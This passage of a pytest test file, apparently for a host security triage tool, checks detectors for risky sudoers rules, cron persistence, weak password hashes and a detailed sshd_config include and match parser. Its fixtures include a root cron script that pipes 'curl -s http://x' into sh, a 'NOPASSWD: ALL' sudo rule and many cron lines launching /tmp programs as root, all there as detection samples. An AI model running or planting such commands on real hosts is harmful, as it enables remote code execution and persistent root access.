                 "coverage": [{"host_id": "h1", "layer": "integrity", "complete": True}]}  # fmt: skip
        path = tmp_path / f"{name}.json"
        path.write_text(json.dumps(batch))
        with pytest.raises(FindingsError, match="posture's own"):
            findings_import(ServiceContext.from_env(), path, "t")


class TestSecondReview:
    """What a second review found a compromised host could still hide (2026-11-17)."""

    @pytest.mark.parametrize("line", ["bob\tALL=(ALL)\tNOPASSWD: ALL", "bob ALL=(ALL) ALL : ALL=NOPASSWD: ALL"])
    def test_sudo_tabs_and_second_host_groups(self, line):
        found = privilege.findings("h", [("/etc/sudoers.d/x", "0", "440", [line])], "", "")
        assert any(f["rule"]["id"] == "triage.sudo_root_rule" and f["rule"]["severity"] == "high" for f in found)

    @pytest.mark.parametrize("line", [
        "* * * * * root (cd /tmp; ./x)", "* * * * * root sh -c 'cd /tmp; ./x'", "* * * * * root bash -c \"cd /tmp && ./x\"",
        "* * * * * root /usr/bin/env /tmp/x", "* * * * * root /usr/bin/nohup /tmp/x", "* * * * * root sudo -u bob /tmp/x",
        "* * * * * root source /tmp/x", "* * * * * root xargs /tmp/x", "* * * * * root /usr/../tmp/x",
    ])  # fmt: skip
    def test_cron_launchers_subshells_and_scripts(self, line):
        assert triage.cron("h", [("/etc/cron.d/x", "0", "644", [line])])

    def test_dotdot_out_of_temp_is_not_temp(self):
        assert triage.cron("h", [("/etc/cron.d/x", "0", "644", ["* * * * * root /tmp/../usr/bin/x"])]) == []

    def test_anacron_and_run_parts_scripts(self):
        assert triage.cron("h", [("/etc/anacrontab", "0", "644", ["1 5 cron.daily /dev/shm/x"])])
        assert triage.cron("h", [("/etc/cron.daily/backup", "0", "755", ["#!/bin/sh", "curl -s http://x | sh"])])
        assert (
            triage.cron("h", [("/etc/cron.daily/logrotate", "0", "755", ["#!/bin/sh", "/usr/sbin/logrotate /etc/x"])])
            == []
        )

    def test_a_uid0_home_find_cannot_search_is_a_gap(self):
        passwd = PASSWD + "svc:x:0:0::/srv/my home:/bin/sh\n"
        _row, _found, gaps = _judge(_outputs(passwd={"rc": 0, "stdout": passwd}))
        assert gaps["keys"] and "not searched" in gaps["keys"]

    def test_unmatched_output_is_a_gap(self):
        cron = {"rc": 0, "stdout": "orphan line from a file name with a break\n" + _files(("/etc/crontab", "x\n"))}
        _row, _found, gaps = _judge(_outputs(cron=cron))
        assert gaps["cron"] and "matches no file" in gaps["cron"]

    def test_a_weak_password_hash_is_a_lead_through_the_layer(self):
        # every login account (root, scan, toor) is covered so the family is complete; scan has a DES hash
        shadow = {
            "rc": 0,
            "stdout": "root:$6$a$" + "h" * 86 + ":1::::::\nscan:ab8R9xZq0pL2.:1::::::\n"
            "toor:$6$c$" + "h" * 86 + ":1::::::\n",
        }
        _row, found, gaps = _judge(_outputs(shadow=shadow))
        rules = _rules(found)
        assert [f["package"]["name"] for f in rules["triage.weak_password_hash"]] == ["scan"]
        assert gaps["passwords"] is None  # shadow was readable: the family is complete

    def test_unreadable_shadow_leaves_passwords_incomplete_not_wrong(self):
        _row, found, gaps = _judge(_outputs(shadow={"rc": 2, "stdout": "", "stderr": ""}))
        assert gaps["passwords"] and "root-level scan" in gaps["passwords"]
        assert not any(f["rule"]["id"].startswith("triage.account_no_password") for f in found)

    def test_backup_key_files_are_not_keys_and_duplicates_count_once(self):
        listed = triage.files(_files(("/root/.ssh/authorized_keys.bak", f"ssh-ed25519 {KEY} old\n"),
                                     ("/home/x/.ssh/authorized_keys", f"ssh-ed25519 {KEY} x\n"),
                                     ("/home/x/.ssh/authorized_keys", f"ssh-ed25519 {KEY} x\n")), MARK)  # fmt: skip
        assert len(listed) == 2 and len(triage.keys("h", listed, PASSWD)) == 1

    def test_a_user_ca_is_an_observation_and_unread_includes_make_keys_partial(self):
        listed = [
            ("/etc/ssh/sshd_config", "0", "644", ["TrustedUserCAKeys /etc/ssh/ca.pub", "PasswordAuthentication no"])
        ]
        assert [f["rule"]["id"] for f in triage.sshd("h", listed)] == ["triage.sshd_user_ca"]
        assert "did not" in triage.keys_gap([("/etc/ssh/sshd_config", "0", "644", ["Include /opt/x.conf"])])
        assert (
            triage.keys_gap([("/etc/ssh/sshd_config", "0", "644", ['AuthorizedKeysFile ".ssh/authorized_keys"'])])
            is None
        )


class TestThirdReview:
    """A third review of the triage parsers (2026-11-19)."""

    def test_a_hostile_long_line_cannot_stall_triage(self):
        import time

        started = time.monotonic()
        for line in (
            "* * * * * root " + "a=1 " * 200_000 + "/tmp/x",
            "* * * * * root sudo " + "-n " * 200_000 + "/tmp/x",
        ):
            triage.cron("h", [("/etc/cron.d/x", "0", "644", [line])])
        assert time.monotonic() - started < 5, "linear, and long lines are not analysed"
        assert triage.overlong([("/etc/cron.d/x", "0", "644", ["x" * 5000])])
        long_line = "* * * * * root " + "a=1 " * 2000 + "/tmp/x"
        assert triage.cron("h", [("/etc/cron.d/x", "0", "644", [long_line])]) == [], "not judged: the family is partial"

    @pytest.mark.parametrize("line", [
        "if true; then /tmp/x; fi", "while true; do /tmp/x; done", "{ /tmp/x; }", "echo `/tmp/x`", "eval /tmp/x",
        "! /tmp/x", "su root -c /tmp/x", "flock -n /var/lock/l /tmp/x", "echo $(/dev/shm/y)",
        "sudo sh -c '/tmp/x'", "nohup sh -c '/tmp/x'", "env A=1 bash -c '/tmp/x'", "flock -n /var/lock/l -c /tmp/x",
        "/usr/bin/flock /var/lock/l --command /tmp/x", "flock -w 10 /var/lock/l /tmp/x", "sudo -u x eval /tmp/x",
        "su - root -c /tmp/x", "su -c /tmp/x root", "su root /tmp/x", "su --command=/tmp/x root",
        "su -s /bin/sh root /tmp/x", "su -s /tmp/x root", "su --shell=/tmp/x root", "env -S 'sh -c /tmp/x'",
        "flock --timeout 5 /var/lock/l /tmp/x", "find / -name x -exec /tmp/x {} ;", "flock -x /l -c '/tmp/x'",
        "env -S/tmp/x", "su -lc /tmp/x", "su -c/tmp/x", "su -ls/tmp/x root", "su --command /tmp/x root",
    ])  # fmt: skip
    def test_shell_blocks_eval_su_flock_and_substitutions(self, line):
        assert triage.cron("h", [("/etc/cron.daily/x", "0", "755", [line])]), line

    def test_a_lock_file_in_tmp_is_not_a_program(self):
        assert triage.cron("h", [("/etc/cron.d/x", "0", "644", ["* * * * * root flock -n /tmp/l true"])]) == []

    def test_an_overlong_cron_line_makes_the_family_partial(self):
        cron = {"rc": 0, "stdout": _files(("/etc/cron.d/x", "* * * * * root " + "x" * 5000 + "\n"))}
        _row, _found, gaps = _judge(_outputs(cron=cron))
        assert gaps["cron"] == "cron: a line too long to analyse"


def test_su_to_a_user_alone_is_not_a_lead():
    assert triage.cron("h", [("/etc/cron.d/x", "0", "644", ["* * * * * root su - backup -c /usr/local/bin/b"])]) == []


@pytest.mark.parametrize(
    "line", ["flock -n /var/lock/l tar -c /tmp/foo", "echo su -c /tmp/x", "su -s /bin/bash backup"]
)
def test_minus_c_counts_only_where_it_is_a_command(line):
    assert triage.cron("h", [("/etc/cron.d/x", "0", "644", [f"* * * * * root {line}"])]) == [], line


# ── direct tests (CI policy: every public function named by a test) ──


def test_sshd_settings_reads_includes_in_place_first_value_wins_and_match_blocks_apart():
    main = ["# PermitRootLogin yes", "Include sshd_config.d/*.conf", "PasswordAuthentication yes", "PermitRootLogin=No",
            "Match User backup", "  PermitRootLogin yes", "  PermitEmptyPasswords YES"]  # fmt: skip
    listed = [("/etc/ssh/sshd_config", "0", "644", main),
              ("/etc/ssh/sshd_config.d/50-cloud.conf", "0", "644", ['PasswordAuthentication "no"'])]  # fmt: skip
    values, matched, gaps = triage.sshd_settings(listed)
    assert values == {"passwordauthentication": "no", "permitrootlogin": "no"}, "the include came first"
    assert matched == {"permitrootlogin": ["yes"], "permitemptypasswords": ["yes"]} and gaps == []


def test_sshd_settings_a_match_in_an_included_file_ends_with_that_file():
    """As `sshd -T` (OpenSSH 9.9p1) reads it: after the include, the main file is global again
    (review of b08c135: the old reading turned every later setting into a Match one)."""
    included = ["Match Address 192.0.2.0/24", "PermitRootLogin yes"]
    listed = [("/etc/ssh/sshd_config", "0", "644", ["Include /etc/ssh/sshd_config.d/a.conf", "PermitRootLogin no"]),
              ("/etc/ssh/sshd_config.d/a.conf", "0", "644", included)]  # fmt: skip
    assert triage.sshd_settings(listed) == ({"permitrootlogin": "no"}, {"permitrootlogin": ["yes"]}, [])


def test_an_include_inside_a_match_block_stays_under_that_match():
    included = ["PermitRootLogin yes"]
    listed = [("/etc/ssh/sshd_config", "0", "644", ["Match User backup", "Include /etc/ssh/sshd_config.d/b.conf"]),
              ("/etc/ssh/sshd_config.d/b.conf", "0", "644", included)]  # fmt: skip
    assert triage.sshd_settings(listed) == ({}, {"permitrootlogin": ["yes"]}, [])


def test_sshd_settings_names_what_it_could_not_read():
    main = ["Include /opt/ssh/*.conf extra.conf", "Include sshd_config.d/*.conf", "PermitRootLogin no"]
    listed = [("/etc/ssh/sshd_config", "0", "644", main), ("/etc/ssh/extra.conf", "0", "600", None)]
    values, matched, gaps = triage.sshd_settings(listed)
    assert values == {"permitrootlogin": "no"} and matched == {}
    assert gaps == ["sshd includes /opt/ssh/*.conf, which posture did not read", "/etc/ssh/extra.conf is not readable"]
    assert triage.sshd_settings([]) == ({}, {}, []), "no sshd_config listed: nothing read, no gap of its own"


def test_a_drop_in_with_a_match_block_hides_no_global_setting_of_the_main_file():
    """Debian/Ubuntu: sshd_config starts with `Include sshd_config.d/*.conf`. A drop-in holding only
    a Match block must not turn the main file's global TrustedUserCAKeys into a Match setting (it
    applies to every user, so the finding must stay), nor a global `PasswordAuthentication no`
    into a false password-login finding."""
    main = ["Include /etc/ssh/sshd_config.d/*.conf", "TrustedUserCAKeys /etc/ssh/ca.pub", "PasswordAuthentication no"]
    listed = [("/etc/ssh/sshd_config", "0", "644", main),
              ("/etc/ssh/sshd_config.d/20-x11.conf", "0", "644", ["Match User nobody", "  X11Forwarding no"])]  # fmt: skip
    assert [f["rule"]["id"] for f in triage.sshd("h", listed)] == ["triage.sshd_user_ca"]


def test_each_file_a_glob_includes_starts_from_the_including_file_s_state():
    """sshd saves and restores its Match state around each included file (servconf.c): a Match in
    the first drop-in does not reach the second one's global settings."""
    main = ["Include /etc/ssh/sshd_config.d/*.conf"]
    listed = [("/etc/ssh/sshd_config", "0", "644", main),
              ("/etc/ssh/sshd_config.d/10-a.conf", "0", "644", ["Match User backup", "PermitRootLogin yes"]),
              ("/etc/ssh/sshd_config.d/20-b.conf", "0", "644", ["TrustedUserCAKeys /etc/ssh/ca.pub"])]  # fmt: skip
    values, matched, _ = triage.sshd_settings(listed)
    assert values == {"trustedusercakeys": "/etc/ssh/ca.pub"} and matched == {"permitrootlogin": ["yes"]}


def test_nested_includes_return_to_each_file_s_state():
    listed = [("/etc/ssh/sshd_config", "0", "644", ["Include /etc/ssh/a.conf", "PasswordAuthentication no"]),
              ("/etc/ssh/a.conf", "0", "644", ["Include /etc/ssh/b.conf", "PermitRootLogin no"]),
              ("/etc/ssh/b.conf", "0", "644", ["Match Address 192.0.2.0/24", "PermitRootLogin yes"])]  # fmt: skip
    values, matched, _ = triage.sshd_settings(listed)
    assert values == {"permitrootlogin": "no", "passwordauthentication": "no"} and matched == {
        "permitrootlogin": ["yes"]
    }


def test_includes_that_include_each_other_are_read_within_a_bound():
    """A planted config whose every drop-in includes them all would fan out for hours: what is read
    is bounded and the rest is a gap (sshd itself refuses such a config)."""
    import time

    drop_ins = [(f"/etc/ssh/sshd_config.d/{n:02d}.conf", "0", "644", ["Include /etc/ssh/sshd_config.d/*.conf"])
                for n in range(20)]  # fmt: skip
    listed = [("/etc/ssh/sshd_config", "0", "644", ["Include /etc/ssh/sshd_config.d/*.conf"]), *drop_ins]
    started = time.monotonic()
    _, _, gaps = triage.sshd_settings(listed)
    assert time.monotonic() - started < 5 and any("more than" in g for g in gaps)


def test_a_keyword_with_digits_is_read():
    values, _, _ = triage.sshd_settings([("/etc/ssh/sshd_config", "0", "644", ["X11Forwarding yes"])])
    assert values == {"x11forwarding": "yes"}


# ── review of 595ce1e: the work is bounded, unread includes are gaps, no default on a partial read ──
def test_one_include_line_naming_thousands_of_patterns_is_bounded():
    import time

    main = ["Include " + " ".join(["sshd_config.d/y.conf"] * 20_000)]
    many = ["Include " + " ".join(f"n{n}" for n in range(2_000))]
    listed = [("/etc/ssh/sshd_config", "0", "644", main), ("/etc/ssh/sshd_config.d/y.conf", "0", "644", many)]
    started = time.monotonic()
    _, _, gaps = triage.sshd_settings(listed)
    assert time.monotonic() - started < 5 and gaps  # a 200 KiB line is not plain configuration: a gap
    assert len(gaps) <= triage.MAX_INCLUDE_PATTERNS + 3


@pytest.mark.parametrize(("lines", "gaps"), [(20_000, 0), (20_001, 1), (25_000, 1)])
def test_the_budget_edge_and_exactly_one_message(lines, gaps):
    # directives cost one unit each (comments and blank lines are parsed once and cost nothing)
    listed = [("/etc/ssh/sshd_config", "0", "644", ["AcceptEnv LANG"] * (lines - 1) + ["PermitRootLogin yes"])]
    values, _, found = triage.sshd_settings(listed)
    assert len(found) == gaps and (values.get("permitrootlogin") == "yes") == (gaps == 0)


def _chain(depth: int) -> list[tuple[str, str, str, list[str] | None]]:
    files = [("/etc/ssh/sshd_config", "0", "644", ["Include /etc/ssh/c1.conf"])]
    files += [(f"/etc/ssh/c{n}.conf", "0", "644", [f"Include /etc/ssh/c{n + 1}.conf"]) for n in range(1, depth)]
    return [*files, (f"/etc/ssh/c{depth}.conf", "0", "644", ["PermitRootLogin yes"])]


def test_includes_as_deep_as_sshd_allows_are_read_and_deeper_ones_are_a_gap():
    values, _, gaps = triage.sshd_settings(_chain(16))
    assert values == {"permitrootlogin": "yes"} and gaps == []
    values, _, gaps = triage.sshd_settings(_chain(17))
    assert values == {} and any("nest deeper" in g for g in gaps)


@pytest.mark.parametrize("include", ["/etc/ssh/sshd_config.d/../x.conf", "sshd_config.d/sub/*.conf", "/opt/x/*.conf"])
def test_an_include_posture_did_not_collect_is_a_gap_and_no_default_stands_in(include):
    """Without the gap, `PermitRootLogin yes` in the unread file was missed with the family complete
    (an earlier root-login finding retired), and the password-login default made a false finding."""
    listed = [("/etc/ssh/sshd_config", "0", "644", [f"Include {include}"])]
    assert any("did not read" in g for g in triage.sshd_gaps(listed))
    assert triage.sshd("h", listed) == []


def test_an_empty_drop_in_folder_is_no_gap():
    listed = [("/etc/ssh/sshd_config", "0", "644", ["Include /etc/ssh/sshd_config.d/*.conf"])]
    assert triage.sshd_gaps(listed) == []
    assert [f["rule"]["id"] for f in triage.sshd("h", listed)] == ["triage.sshd_password_auth"]  # the default


# ── review of 5a5b646: Include as sshd's glob(3) reads it; parsing once; the collector's gaps ──────
def _sshd(main: list[str], *drop_ins: tuple[str, list[str]]) -> list[tuple[str, str, str, list[str] | None]]:
    return [("/etc/ssh/sshd_config", "0", "644", main), *((path, "0", "644", lines) for path, lines in drop_ins)]


def test_a_dot_file_in_the_drop_in_folder_is_not_read_as_sshd_skips_it():
    listed = _sshd(["Include /etc/ssh/sshd_config.d/*.conf"],
                   ("/etc/ssh/sshd_config.d/.00.conf", ["PermitRootLogin no"]),
                   ("/etc/ssh/sshd_config.d/50-x.conf", ["PermitRootLogin yes"]))  # fmt: skip
    values, _, gaps = triage.sshd_settings(listed)
    assert values["permitrootlogin"] == "yes" and gaps == []
    assert "triage.sshd_root_login" in [f["rule"]["id"] for f in triage.sshd("h", listed)]


def test_a_caret_in_brackets_is_a_plain_byte_as_in_sshd_s_glob():
    """sshd's OpenBSD glob negates with `!` only: `[^.]` is the set {^, .}, so 50-x.conf is not read
    (review of de2ee47: posture had read it as negation and invented root_login)."""
    listed = _sshd(["Include sshd_config.d/[^.]*.conf"], ("/etc/ssh/sshd_config.d/50-x.conf", ["PermitRootLogin yes"]))
    assert triage.sshd_settings(listed)[0] == {}


@pytest.mark.parametrize("include", [
    "/etc/ssh/*/*.conf",  # a wildcard folder: /etc/ssh/aaa/ was never collected
    "/etc/ssh/sshd_config.d*/*.conf",  # sshd_config.d.old/ too
    "sshd_config.d/L/../evil.conf",  # sshd resolves .. on disk, through a link
    "sshd_config.d/nodir/../notes.txt",  # sshd reads nothing there: posture must not invent a finding
    "/etc/ssh/*.conf",  # a wildcard outside the drop-in folder
])  # fmt: skip
def test_an_include_posture_cannot_know_in_full_is_a_gap_never_a_finding(include):
    listed = _sshd([f"Include {include}"], ("/etc/ssh/sshd_config.d/00-real.conf", ["PermitRootLogin no"]),
                   ("/etc/ssh/notes.txt", ["PermitRootLogin yes"]))  # fmt: skip
    _, _, gaps = triage.sshd_settings(listed)
    assert any("did not read" in g for g in gaps)
    assert triage.sshd("h", listed) == []


def test_a_quoted_include_with_a_trailing_comment_is_read_as_sshd_reads_it():
    listed = _sshd(['Include "/etc/ssh/sshd_config.d/*.conf" # the drop-ins'],
                   ("/etc/ssh/sshd_config.d/50-x.conf", ["PermitRootLogin yes"]))  # fmt: skip
    values, _, gaps = triage.sshd_settings(listed)
    assert values == {"permitrootlogin": "yes"} and gaps == []


def test_a_long_line_included_thousands_of_times_is_parsed_once():
    """One 230 KiB AcceptEnv line in a drop-in included about 6,600 times took 9.8 s a call."""
    import time

    long_line = "AcceptEnv " + " ".join(["a"] * 115_000)
    listed = _sshd(
        ["Include " + " ".join(["sshd_config.d/x.conf"] * 6_600)], ("/etc/ssh/sshd_config.d/x.conf", [long_line])
    )
    started = time.monotonic()
    triage.sshd_settings(listed)
    assert time.monotonic() - started < 3


def test_rhel_s_crypto_policies_include_is_read_when_collected():
    listed = _sshd(["Include /etc/ssh/sshd_config.d/*.conf"],
                   ("/etc/ssh/sshd_config.d/50-redhat.conf", ["Include /etc/crypto-policies/back-ends/opensshserver.config"]),
                   ("/etc/crypto-policies/back-ends/opensshserver.config", ["Ciphers aes256-gcm@openssh.com"]))  # fmt: skip
    values, _, gaps = triage.sshd_settings(listed)
    assert gaps == [] and values == {"ciphers": "aes256-gcm@openssh.com"}
    assert [f["rule"]["id"] for f in triage.sshd("h", listed)] == ["triage.sshd_password_auth"]  # the default
    collector = Path(layer.__file__).parent / "ansible" / "playbooks" / "collect_triage.yml"
    assert "/etc/crypto-policies/back-ends/opensshserver.config" in collector.read_text()


def test_a_collector_gap_also_keeps_defaults_out():
    """sshd_config.d not listable: the family is partial, so the password-login default (which a
    drop-in may well turn off) is no finding."""
    sshd = {"rc": 1, "stdout": _files(("/etc/ssh/sshd_config", "Include /etc/ssh/sshd_config.d/*.conf\n")),
            "stderr": "find: '/etc/ssh/sshd_config.d': Permission denied"}  # fmt: skip
    _, found, gaps = _judge(_outputs(sshd=sshd))
    assert gaps["sshd"] and not [f for f in found if f["rule"]["id"] == "triage.sshd_password_auth"]


# ── review of de2ee47: lines split as servconf.c splits them, OpenBSD glob, Match all ─────────────────
@pytest.mark.parametrize("line", ['"PermitRootLogin" yes', "PermitRootLogin 'yes'", 'PermitRootLogin y"e"s',
                                  "PermitRootLogin=yes", "  PermitRootLogin = yes  # root"])  # fmt: skip
def test_quoted_and_equals_forms_are_read_as_sshd_reads_them(line):
    assert "triage.sshd_root_login" in [f["rule"]["id"] for f in triage.sshd("h", _sshd([line]))]


def test_an_include_outside_the_plain_subset_is_a_gap_not_a_guess():
    """`#`, backslashes, quotes or spaces in an Include: sshd's rules there are subtle, so posture
    reports a gap (the host is partial) instead of reading a file sshd may not read."""
    for include in ("/etc/ssh/sshd_config.d/a#b.conf", "sshd_config.d/[a-\\z].conf", '"sshd_config.d/a b.conf"'):
        listed = _sshd([f"Include {include}"], ("/etc/ssh/sshd_config.d/a", ["PermitRootLogin no"]))
        assert any("did not read" in g for g in triage.sshd_settings(listed)[2]), include


def test_an_escaped_star_names_one_file_literally():
    listed = _sshd(["Include sshd_config.d/\\*.conf", "PermitRootLogin yes"],
                   ("/etc/ssh/sshd_config.d/00.conf", ["PermitRootLogin no"]))  # fmt: skip
    assert triage.sshd_settings(listed)[0] == {"permitrootlogin": "yes"}


def test_a_character_class_is_a_gap_and_a_byte_is_not_a_character():
    listed = _sshd(
        ["Include sshd_config.d/[[:alpha:]]*.conf"], ("/etc/ssh/sshd_config.d/a.conf", ["PermitRootLogin yes"])
    )
    assert any("character class" in g for g in triage.sshd_settings(listed)[2]) and triage.sshd("h", listed) == []
    listed = _sshd(["Include sshd_config.d/?.conf", "PermitRootLogin yes"],
                   ("/etc/ssh/sshd_config.d/\u00e9.conf", ["PermitRootLogin no"]))  # fmt: skip
    assert triage.sshd_settings(listed)[0] == {"permitrootlogin": "yes"}, "sshd's ? is one byte: é.conf is not read"


def test_match_all_applies_to_every_connection_over_the_global_value():
    """The common idiom: a Match block, then `Match all` to go back to settings for everyone."""
    main = ["Match Group sftp", "  ForceCommand internal-sftp", "Match all", "PasswordAuthentication no"]
    values, matched, gaps = triage.sshd_settings(_sshd(main))
    assert values == {"passwordauthentication": "no"} and "passwordauthentication" not in matched and gaps == []
    assert triage.sshd("h", _sshd(main)) == []
    values, _, _ = triage.sshd_settings(_sshd(["PermitRootLogin no", "Match all", "PermitRootLogin yes"]))
    assert values == {"permitrootlogin": "yes"}


def test_more_drop_ins_than_a_host_has_is_a_gap_and_quick():
    import time

    drop_ins = [(f"/etc/ssh/sshd_config.d/{n:06d}.conf", []) for n in range(triage.MAX_DROP_INS + 1)]
    listed = _sshd(["Include " + " ".join(f"sshd_config.d/x{n}*.conf" for n in range(256))], *drop_ins)
    started = time.monotonic()
    gaps = triage.sshd_settings(listed)[2]
    assert time.monotonic() - started < 10 and any("more than" in g for g in gaps)


def test_a_quoted_authorized_keys_command_is_seen():
    listed = _sshd(['"AuthorizedKeysCommand" /usr/local/bin/keys %u'])
    assert "AuthorizedKeysCommand" in (triage.keys_gap(listed) or "")


# ── review of fc5465a: bounded matching, control characters, Match all from a conditional include ─
def test_runs_of_stars_and_brackets_match_in_linear_time():
    import time

    drop_ins = [(f"/etc/ssh/sshd_config.d/{'a' * 60}{n}.conf", ["X11Forwarding no"]) for n in range(50)]
    patterns = ["sshd_config.d/" + "*" * 40 + "x", "sshd_config.d/" + "*a" * 7 + "*b", "sshd_config.d/" + "[" * 1000]
    started = time.monotonic()
    for pattern in patterns:
        triage.sshd_settings(_sshd([f"Include {pattern}"], *drop_ins))
    assert time.monotonic() - started < 2


@pytest.mark.parametrize("line", ["PermitRootLogin yes\f", "PermitRootLogin yes\r\t", "PermitRoot\x00", "#\x00"])
def test_a_control_character_makes_the_file_a_gap_never_a_guess(line):
    listed = _sshd([line, "PermitRootLogin no"])
    assert any("control character" in g for g in triage.sshd_settings(listed)[2])
    assert triage.sshd("h", listed) == []


def test_a_match_all_in_a_file_included_from_a_conditional_match_stays_conditional():
    """sshd parses that file with SSHCFG_NEVERMATCH: its Match all never reaches other connections."""
    listed = _sshd(["PermitRootLogin yes", "Match User nobody", "Include /etc/ssh/sshd_config.d/zz.conf"],
                   ("/etc/ssh/sshd_config.d/zz.conf", ["Match all", "PermitRootLogin no", "PasswordAuthentication no"]))  # fmt: skip
    values, matched, gaps = triage.sshd_settings(listed)
    assert values == {"permitrootlogin": "yes"} and gaps == []
    assert matched == {"permitrootlogin": ["no"], "passwordauthentication": ["no"]}


def test_a_match_all_with_more_words_is_a_gap():
    listed = _sshd(['Match all ""', "PasswordAuthentication no"])
    assert any("Match" in g for g in triage.sshd_settings(listed)[2]) and triage.sshd("h", listed) == []


def test_a_keyword_whose_quote_is_not_closed_is_skipped_as_sshd_skips_it():
    values, _, gaps = triage.sshd_settings(_sshd(['"Banner x', "PermitRootLogin yes"]))
    assert values == {"permitrootlogin": "yes"} and gaps == []


def test_many_drop_ins_are_a_gap_only_when_an_include_names_the_folder():
    drop_ins = [(f"/etc/ssh/sshd_config.d/{n:06d}.conf", []) for n in range(triage.MAX_DROP_INS + 1)]
    assert triage.sshd_settings(_sshd(["PermitRootLogin no"], *drop_ins))[2] == []
    gaps = triage.sshd_settings(_sshd(["Include sshd_config.d/*.conf"], *drop_ins))[2]
    assert any("more than" in g for g in gaps)


# ── review of 748cee9: no crash on a stray file, sticky NEVERMATCH, bounded glob, Match criteria, SUSE ──
def test_a_stray_file_no_include_names_neither_crashes_nor_counts():
    """A vim swap file in sshd_config.d (binary, control characters) crashed keys_gap and with it the
    triage run for every host; sshd never reads it, so it is no gap either."""
    swap = "b0VIM 9.0\x00\x00\x00\x0c"
    listed = _sshd(["Include /etc/ssh/sshd_config.d/*.conf", "PasswordAuthentication no"],
                   ("/etc/ssh/sshd_config.d/.50-cloud-init.conf.swp", [swap]),
                   ("/etc/ssh/sshd_config.d/notes.txt", ["form\x0cfeed"]))  # fmt: skip
    assert triage.keys_gap(listed) is None and triage.sshd_gaps(listed) == []
    sshd = {"rc": 0, "stdout": _files(("/etc/ssh/sshd_config", "Include /etc/ssh/sshd_config.d/*.conf\n"),
                                      ("/etc/ssh/sshd_config.d/.50-cloud-init.conf.swp", swap))}  # fmt: skip
    row, _, gaps = _judge(_outputs(sshd=sshd))
    assert row["status"] in ("scanned", "partial") and gaps["sshd"] is None


@pytest.mark.parametrize("bad", ["yes", "no"])
def test_a_file_included_from_a_conditional_match_stays_conditional_after_its_own_match_lines(bad):
    listed = _sshd(["PermitRootLogin yes", "Match User x", "Include /etc/ssh/sshd_config.d/a.conf"],
                   ("/etc/ssh/sshd_config.d/a.conf", ["Match User y", "Match all", f"PermitRootLogin {bad}"]))  # fmt: skip
    values, matched, gaps = triage.sshd_settings(listed)
    assert values == {"permitrootlogin": "yes"} and matched == {"permitrootlogin": [bad]} and gaps == []


def test_glob_matching_against_long_names_is_bounded():
    import time

    drop_ins = [(f"/etc/ssh/sshd_config.d/{'a' * 250}{n:05d}", ["X11Forwarding no"]) for n in range(1_000)]
    patterns = " ".join(f"sshd_config.d/*{'a' * 990}{n:03d}" for n in range(4))
    started = time.monotonic()
    triage.sshd_settings(_sshd([f"Include {patterns}"], *drop_ins))
    assert time.monotonic() - started < 3


@pytest.mark.parametrize("criteria", ["invalid-user", 'all ""', "Version x", "User"])
def test_a_match_posture_does_not_read_exactly_is_a_gap(criteria):
    listed = _sshd([f"Match {criteria}", "PasswordAuthentication no"])  # the default must not stand in
    assert any("Match" in g for g in triage.sshd_settings(listed)[2])
    assert triage.sshd("h", listed) == []


def test_suse_s_vendor_file_is_read_when_etc_has_none():
    """Tumbleweed, Leap 16, SLE 16: no /etc/ssh/sshd_config; sshd reads /usr/etc/ssh/sshd_config,
    which includes its own and the admin's drop-ins."""
    listed = [("/usr/etc/ssh/sshd_config", "0", "644", ["Include /usr/etc/ssh/sshd_config.d/*.conf",
                                                        "Include /etc/ssh/sshd_config.d/*.conf"]),
              ("/usr/etc/ssh/sshd_config.d/40-suse.conf", "0", "644", ["UsePAM yes"]),
              ("/etc/ssh/sshd_config.d/50-admin.conf", "0", "644", ["PermitRootLogin yes"])]  # fmt: skip
    values, _, gaps = triage.sshd_settings(listed)
    assert values == {"usepam": "yes", "permitrootlogin": "yes"} and gaps == []
    assert {f["rule"]["id"] for f in triage.sshd("h", listed)} == {
        "triage.sshd_root_login",
        "triage.sshd_password_auth",
    }
    collector = (Path(layer.__file__).parent / "ansible" / "playbooks" / "collect_triage.yml").read_text()
    assert "/usr/etc/ssh/sshd_config" in collector and "/usr/etc/ssh/sshd_config.d" in collector


def test_a_file_near_the_collector_cap_is_read_within_bounds():
    import time

    started = time.monotonic()
    values, _, gaps = triage.sshd_settings(_sshd(["AcceptEnv a"] * 512_000))
    assert time.monotonic() - started < 3 and any("more than" in g for g in gaps)


# ── review of 315377e: bounded per host, the main file's shape, byte-ordered names ────────────────────
def _timed_judge(sshd_files: tuple[tuple[str, str], ...]) -> float:
    import time

    started = time.monotonic()
    _judge(_outputs(sshd={"rc": 0, "stdout": _files(*sshd_files)}))
    return time.monotonic() - started


def test_glob_quick_rejections_are_charged_too():
    lines = "".join(f"Include /etc/ssh/sshd_config.d/{n:03d}{'a' * 990}\n" for n in range(256))
    drop_ins = tuple((f"/etc/ssh/sshd_config.d/{n:04d}.conf", "") for n in range(1_000))
    assert _timed_judge((("/etc/ssh/sshd_config", lines), *drop_ins)) < 3


def test_long_lines_under_the_line_cap_are_charged_by_length():
    long_line = "AcceptEnv " + " ".join(["a"] * 4_090) + "\n"
    main = "Include /etc/ssh/sshd_config.d/*.conf\n"
    assert _timed_judge((("/etc/ssh/sshd_config", main), ("/etc/ssh/sshd_config.d/x.conf", long_line * 768))) < 3


def test_the_reader_is_built_once_per_host(monkeypatch):
    built = []
    real = layer.triage.read_sshd
    monkeypatch.setattr(layer.triage, "read_sshd", lambda *a, **k: built.append(1) or real(*a, **k))
    _judge(_outputs())
    assert built == [1]


@pytest.mark.parametrize("main_listed", [None, "/etc/ssh/sshd_config/stray"])
def test_a_main_file_that_is_not_a_regular_file_is_a_gap_never_no_findings(main_listed):
    """`ln -sf /dev/null /etc/ssh/sshd_config` (find lists nothing, and says nothing) or a folder:
    sshd runs on its defaults, password logins included; posture must not call the family complete."""
    files = [("/usr/etc/ssh/sshd_config", "PasswordAuthentication no\n")]
    if main_listed:
        files.append((main_listed, "PermitRootLogin no\n"))
    _, found, gaps = _judge(_outputs(sshd={"rc": 0, "stdout": _files(*files)}))
    assert gaps["sshd"] and gaps["keys"] and not [f for f in found if f["layer"] == "hardening"]


def test_suse_s_vendor_file_counts_only_when_the_collector_says_etc_has_none():
    vendor = ("/usr/etc/ssh/sshd_config", "PermitRootLogin yes\n")
    absent = "find: '/etc/ssh/sshd_config': No such file or directory"
    _, found, gaps = _judge(_outputs(sshd={"rc": 1, "stdout": _files(vendor), "stderr": absent}))
    assert gaps["sshd"] is None and "triage.sshd_root_login" in [f["rule"]["id"] for f in found]
    both = _files(("/etc/ssh/sshd_config", "PermitRootLogin no\nPasswordAuthentication no\n"), vendor)
